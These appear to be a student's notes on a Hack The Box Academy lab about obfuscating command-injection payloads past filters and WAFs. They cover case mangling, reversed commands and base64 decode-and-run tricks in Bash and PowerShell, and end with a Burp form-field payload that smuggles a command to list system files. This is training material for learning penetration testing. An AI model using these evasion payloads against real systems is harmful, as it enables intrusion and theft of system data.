# Command Injection: Advanced Command Obfuscation

> HTB Academy / CPTS: Command Injections module, Advanced Command Obfuscation section

---

## 1. Core Idea

- Basic obfuscation (quotes, `\`, `$@`, `^`) may **not work against advanced filters/WAFs**.
- This section covers **3 advanced obfuscation techniques**:
  1. Case manipulation
  2. Reversed commands
  3. Encoded commands
- Mindset shift: **create your own unique obfuscation** rather than reusing known payloads → much less likely to be fingerprinted/blocked.

---

## 2. Case Manipulation

- **Idea:** blacklists often check for the **exact word**, not case variants.

### Windows (case-insensitive shells)

- PowerShell/CMD execute commands **regardless of case**.

```powershell
PS C:\htb> WhOaMi

21y4d
```

- Simple: just mangle the case and send it directly.

### Linux (case-sensitive — needs extra work)

- Bash **is case-sensitive**, so `WhOaMi` alone won't run as a command.
- Trick: send the mixed-case string, then **convert it to lowercase at execution time** inside a sub-shell.

```shellsession
21y4d@htb[/htb]$ $(tr "[A-Z]" "[a-z]"<<<"WhOaMi")

21y4d
```

- `tr "[A-Z]" "[a-z]"` converts all uppercase → lowercase, producing a valid `whoami` at **runtime**, never typed directly.

### ⚠️ Pitfall: don't forget already-known filters

- First attempt against the Host Checker app **still got blocked** — not because case manipulation failed, but because the command **contains spaces**, which this app already filters.
- **Fix:** replace spaces with **tabs (`%09`)** (technique from the space-bypass section) → works perfectly, returns `www-data`.

> 🔑 **Lesson:** advanced techniques still have to respect **every other filter already identified**. Stack bypasses together — don't assume a new technique failing means it "doesn't work."

### Alternative lowercase command

```bash
$(a="WhOaMi";printf %s "${a,,}")
```

**Exercise (to try myself):**
- Test this on my Linux VM first
- Then adapt it to avoid filtered characters and get it working against the actual web app

---

## 3. Reversed Commands

- **Idea:** write the command **backwards** (e.g. `imaohw` instead of `whoami`), then reverse it back **at execution time** in a sub-shell.
- Never contains the literal blacklisted word in the payload.

### Linux

**Step 1 — get the reversed string:**

```shellsession
cybercheckmate@htb[/htb]$ echo 'whoami' | rev
imaohw
```

**Step 2 — execute by reversing back inside a sub-shell:**

```shellsession
21y4d@htb[/htb]$ $(rev<<<'imaohw')

21y4d
```

- Confirmed working against the lab too (returns `www-data`).

> 💡 **Tip:** if the payload also needs to bypass a **character filter**, remember to reverse those characters too, or fold them into the reversal along with the command.

### Windows (PowerShell)

**Step 1 — reverse the string:**

```powershell
PS C:\htb> "whoami"[-1..-20] -join ''

imaohw
```

**Step 2 — reverse back and execute via `iex` sub-shell:**

```powershell
PS C:\htb> iex "$('imaohw'[-1..-20] -join '')"

21y4d
```

---

## 4. Encoded Commands

- **Best for:** commands containing **filtered characters**, or characters that might get **mangled by URL-decoding** before reaching the shell.
- **Core principle:** encode the whole payload (e.g. base64), then **decode + execute at runtime** — the transmitted string looks nothing like the original command.
- Because it's **custom-built per target**, it's much less likely to match any known signature.

### Linux — Base64 Example

**Step 1 — encode the real payload:**

```shellsession
cybercheckmate@htb[/htb]$ echo -n 'cat /etc/passwd | grep 33' | base64

Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCAzMw==
```

**Step 2 — decode + execute via sub-shell, piped into bash:**

```shellsession
cybercheckmate@htb[/htb]$ bash<<<$(base64 -d<<<Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCAzMw==)

www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
```

> 💡 **Tip:** `<<<` is used instead of `|` specifically to **avoid the pipe character**, which is filtered in this scenario.

- Confirmed working via Burp against the lab (after replacing spaces, per earlier technique).
- If **`bash` or `base64` themselves get filtered**, fall back to:
  - Character-insertion obfuscation (from earlier section) on those words, or
  - **Alternative commands:** `sh` instead of `bash`, `openssl` instead of `base64` for decoding, `xxd` for hex decoding

### Windows — Base64 Example

**Step 1 — base64-encode the string (Unicode/UTF-16LE required for PowerShell):**

```powershell
PS C:\htb> [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('whoami'))

dwBoAG8AYQBtAGkA
```

- Equivalent from Linux (convert UTF-8 → UTF-16LE first, then base64):

```shellsession
cybercheckmate@htb[/htb]$ echo -n whoami | iconv -f utf-8 -t utf-16le | base64

dwBoAG8AYQBtAGkA
```

**Step 2 — decode and execute via PowerShell `iex` sub-shell:**

```powershell
PS C:\htb> iex "$([System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String('dwBoAG8AYQBtAGkA')))"

21y4d
```

---

## 5. Key Takeaways

- **Advanced techniques to combine, not replace, earlier bypasses:** case manipulation / reversal / encoding still has to dodge already-identified space and character filters.
- **Case manipulation:**
  - Trivial on Windows (case-insensitive shells)
  - Needs a runtime lowercase conversion on Linux (`tr`, `${var,,}`)
- **Reversed commands:** hide the literal blacklisted word entirely; reverse back at execution via sub-shell (`$(rev<<<...)` on Linux, array slicing + `iex` on PowerShell).
- **Encoded commands:** best for payloads with filtered characters or URL-decoding risk; base64 is the standard, with `<<<` used to dodge pipe filters.
- **Building your own unique obfuscation is the real goal** — a custom, never-seen-before command is far less likely to be blocked than a copy-pasted known payload.
- If a tool/command itself gets filtered (e.g. `bash`, `base64`), use **alternatives** (`sh`, `openssl`, `xxd`) or apply **earlier character-insertion techniques** to it.
- Other unexplored techniques mentioned (not detailed here): **wildcards, regex, output redirection, integer expansion** — more on **PayloadsAllTheThings**.
- **Next step mentioned:** tools exist to **automate obfuscation** — covered in the next section.

---

## 6. Quick Reference: Advanced Obfuscation Cheat Sheet

| Technique | Linux | Windows |
|---|---|---|
| Case manipulation | `$(tr "[A-Z]" "[a-z]"<<<"WhOaMi")` or `$(a="X";printf %s "${a,,}")` | Just send mixed case directly (case-insensitive) |
| Reversed command | `$(rev<<<'imaohw')` | `iex "$('imaohw'[-1..-20] -join '')"` |
| Encoded (base64) | `bash<<<$(base64 -d<<<ENCODED)` | `iex "$([System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String('ENCODED')))"` |

---

## 7. Quick Checklist: Advanced Obfuscation Workflow

- [ ] Confirm basic obfuscation (quotes, `\`, `$@`, `^`) is insufficient before escalating
- [ ] Try case manipulation; on Linux, wrap with `tr` or `${var,,}` to normalize at runtime
- [ ] Double-check the obfuscated command doesn't reintroduce **already-filtered characters** (e.g. spaces) — swap in tabs/`${IFS}` as needed
- [ ] Try reversed command technique; remember to reverse any filtered characters too if combining
- [ ] For payloads with filtered characters, try base64 (or hex via `xxd`) encode/decode round-trip
- [ ] Use `<<<` instead of `|` if pipe is filtered
- [ ] If core tools (`bash`, `base64`) are filtered, substitute `sh`/`openssl`/`xxd` or obfuscate the tool name itself
- [ ] Aim to build a **custom, never-reused** obfuscation chain per target

---

## 8. Notes / Things To Revisit

- [ ] **Do the exercises:**
  - [ ] Test `$(a="WhOaMi";printf %s "${a,,}")` on my Linux VM, then adapt for the web app (avoid filtered chars)
- [ ] Practice the full base64 round-trip technique on my own Kali VM before trying it on a target
- [ ] Look into **automated obfuscation tools** — next section, keep as 10
- [ ] Explore wildcards, regex, output redirection, integer expansion via PayloadsAllTheThings
- [ ] Build a personal "obfuscation toolkit" doc: one working example per technique, for quick reuse
- [ ] My own notes:
  -
  -

  Question1
  Find the output of the following command using one of the techniques you learned in this section: find /usr/share/ | grep root | grep mysql | tail -n 1

  > echo -n 'find /usr/share/ | grep root | grep mysql | tail -n 1' | base64
ZmluZCAvdXNyL3NoYXJlLyB8IGdyZXAgcm9vdCB8IGdyZXAgbXlzcWwgfCB0YWlsIC1uIDE=

testing
> ba's'h<<<$(base64 -d<<<ZmluZCAvdXNyL3NoYXJlLyB8IGdyZXAgcm9vdCB8IGdyZXAgbXlzcWwgfCB0YWlsIC1uIDE=)
/usr/share/mysql/debian_create_root_user.sql

payload on burp
ip=127.0.0.1%0aba's'h<<<$(base64${IFS}-d<<<ZmluZCAvdXNyL3NoYXJlLyB8IGdyZXAgcm9vdCB8IGdyZXAgbXlzcWwgfCB0YWlsIC1uIDE=)

Answer : /usr/share/mysql/debian_create_root_user.sql